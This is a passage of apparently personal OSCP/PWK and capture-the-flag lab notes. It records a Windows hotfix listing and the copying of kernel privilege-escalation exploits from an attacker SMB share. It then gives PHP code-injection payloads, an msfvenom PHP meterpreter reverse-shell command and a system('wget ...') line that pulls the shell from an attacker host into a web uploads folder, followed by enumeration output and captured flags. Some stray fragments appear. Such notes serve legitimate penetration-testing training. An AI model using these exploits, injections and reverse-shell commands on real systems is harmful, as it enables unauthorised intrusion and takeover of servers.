# OSCP PWK Labs - pages 541-544 (10.10.14.3)

> Split from `A2.PWKLabs.pdf`
> Category: `labs`
> Pages: 541-544

## Page 541

[145]: KB3061518
[146]: KB3067903
[147]: KB3068708
[148]: KB3071756
[149]: KB3072305
[150]: KB3074543
[151]: KB3075220
[152]: KB3075226
[153]: KB3076895
[154]: KB3078601
[155]: KB3078667
[156]: KB3080079
[157]: KB3080149
[158]: KB3084135
[159]: KB3086255
[160]: KB3092601
[161]: KB3092627
[162]: KB3093513
[163]: KB3097989
[164]: KB3101722
[165]: KB3102429
[166]: KB3107998
[167]: KB3108371
[168]: KB3108381
[169]: KB3108664
[170]: KB3109103
[171]: KB3109560
[172]: KB3110329
[173]: KB3115858
[174]: KB3118401
[175]: KB3122648
[176]: KB3123479
[177]: KB3126446
[178]: KB3126587
[179]: KB3127220
[180]: KB3133977
[181]: KB3137061
[182]: KB3138378
[183]: KB3138612
[184]: KB3138910

## Page 542

[185]: KB3139398
             [186]: KB3139914
             [187]: KB3140245
             [188]: KB3147071
             [189]: KB3150220
             [190]: KB3150513
             [191]: KB3155178
             [192]: KB3156016
             [193]: KB3156019
             [194]: KB3159398
             [195]: KB3161102
             [196]: KB3161949
             [197]: KB3161958
             [198]: KB3172605
             [199]: KB3177467
             [200]: KB3179573
             [201]: KB3184143
             [202]: KB3185319
             [203]: KB4014596
             [204]: KB4019990
             [205]: KB4040980
             [206]: KB976902
             [207]: KB982018
             [208]: KB4054518
Network Card(s):      1 NIC(s) Installed.
             [01]: Intel(R) PRO/1000 MT Network Connection
                 Connection Name: Local Area Connection
                 DHCP Enabled: No
                 IP address(es)
                 [01]: 10.10.10.74

C:\Windows\system32>




Copy \\10.10.14.3\\ROPNOP\cve-2016-7255.exe

copy \\10.10.14.3\\ROPNOP\SetWindowLongPtr_Exploit.exe
SetWindowLongPtr_Exploit.exe

## Page 543

Rooted :

Aa4beed1c0584445ab463a6747bd06e9

So we ended up running
windows/local/ms14_070_tcpip_ioctl

Once you have a shell you can use metasploit local_exploit_suggestor and
then try the list of exploits that is when .


copy \\10.10.14.13\\ROPNOP\\35936.exe

9255/tcp



Comilibt
04 July 2018
00:45


sekenetodipuoks

skoupidotenekes


skoupidotenekes

sekenetodipuoks

so when we found there is a php vuln coz the day mentioned php and also
remember soon as you see a xss try to iject a php by doing php --><?php
phpinfo();?><!-- in the url or box

//do a pwd and ls

<?php system("ls -l );?>


//used meterpreter to create us a shell and we know uploads folder exist

## Page 544

msfvenom -p php/meterpreter_reverse_tcp LHOST=10.10.14.8 LPORT=555 -f
raw > shell.php


<?php system("wget http://10.10.14.8:200/shell.php -O
/var/www/html/uploads/shell.php");?>


//enumeration


No LSB modules are available.
Distributor ID:     Ubuntu
Description:      Ubuntu 16.04.2 LTS
Release:      16.04
Codename:        xenial
www-data@calamity:/var/www/html$ uname -mrs
uname -mrs
Linux 4.4.0-81-generic i686
www-data@calamity:/var/www/html$


alarmclocks app dontforget.txt intrusions peda recov.wav user.txt
www-data@calamity:/home/xalvas$ cat user.txt
cat user.txt
0790e7be60d5cd7faeeb9ac550762e5e
www-data@calamity:/home/xalvas
